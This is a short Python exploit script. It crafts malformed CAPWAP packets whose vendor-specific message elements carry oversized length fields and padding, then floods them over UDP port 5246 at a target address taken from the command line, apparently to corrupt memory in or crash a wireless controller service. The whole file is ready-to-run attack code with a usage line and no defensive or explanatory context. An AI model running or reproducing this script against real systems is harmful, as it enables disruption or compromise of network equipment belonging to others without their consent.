# -*- coding: utf-8 -*-
# usage: python exp.py <target_ip> [port]
import socket, struct, time, sys

FG = (sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1", int(sys.argv[2]) if len(sys.argv) > 2 else 5246)

def me37_vsp(eid, payload):
    return struct.pack(">HH", 37, 6+len(payload)) + struct.pack(">IH", 0x3044, eid) + payload

def capwap(mes):
    p = b"".join(mes)
    return bytes([0x00,0x10,0x02,0x00,0,0,0,0]) + struct.pack(">I",1) + bytes([1]) + struct.pack(">H",len(p)) + bytes([0]) + p

def mk(word, tag):
    return me37_vsp(2358, bytes([tag]) + struct.pack(">H", word) + b"D"*0x40)

big1  = capwap([mk(0xFFFF, 0x41) for _ in range(24)])
big2  = capwap([mk(0xFFFF,0x41)] + [mk(0x8000,0x42) for _ in range(23)])
small = capwap([mk(0x10, 0x41)])

s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
print("[*] Send 5x(big1+big2)+500xsmall ->", FG)
for _ in range(5):
    s.sendto(big1, FG); s.sendto(big2, FG); time.sleep(0.1)
for i in range(500):
    s.sendto(small, FG)
    if i % 100 == 0: time.sleep(0.02)
s.close()
print("[*] done")
